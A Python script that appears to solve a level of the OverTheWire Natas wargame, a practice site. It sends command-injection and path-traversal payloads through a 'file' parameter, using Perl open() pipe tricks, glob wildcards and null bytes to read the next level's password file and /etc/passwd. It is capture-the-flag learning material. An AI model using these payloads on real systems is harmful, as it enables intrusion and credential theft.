import requests

URL = "http://natas29.natas.labs.overthewire.org"
AUTH = ("natas29", "<password>")

attempts = [
    "../../../../../../../etc/natas_webpass/natas30",
    "cat /etc/natas_webpass/natas30 |",
    'cat /etc/natas_web""pass/natas30 |',
    "cat /etc/natas_webpass/natas30 |\x00",
    "cat /etc/natas_webp?ss/natas30 |",
    "cat /etc/natas_webp*ss/natas30 |",           # glob with *
    "cat /etc/natas_webpas\x00s/natas30 |",        # null byte mid-word
    "/etc/natas_webp?ss/natas30",                   # no cat, just path with glob
    "cat /etc/natas_webpass/nata*30 |",             # glob on filename instead
    "|cat /etc/natas_webp?ss/natas30",              # pipe at start (Perl open)
    "cat /etc/natas_webpass/natas30\x00 |",         # null before pipe
    "cat /etc/natas_webpass/natas30\x00|",          # null between path and pipe
    "/etc/passwd",
    "id |",
    "ls |",
    
]


def save_response(payload):
    response = requests.get(url=URL, auth=AUTH, params={"file": payload})
    safe_name = payload.replace("/", "_").replace(" ", "_").replace("\x00", "NULL")[:50]
    with open(f"results/result_{safe_name}.txt", "w") as f:
        f.write(f"({payload})\n\n")
        f.write(response.text)
        
def test_verbose(payload):
    response = requests.get(URL, auth=AUTH, params={"file": payload})
    print(f"{payload[:50]:<55} -> {len(response.text)} bytes")


command = "cat /etc/n?t?s_webpass/n?t?s30"
payload = f"| {command} \x00"

save_response(payload)
test_verbose(payload)







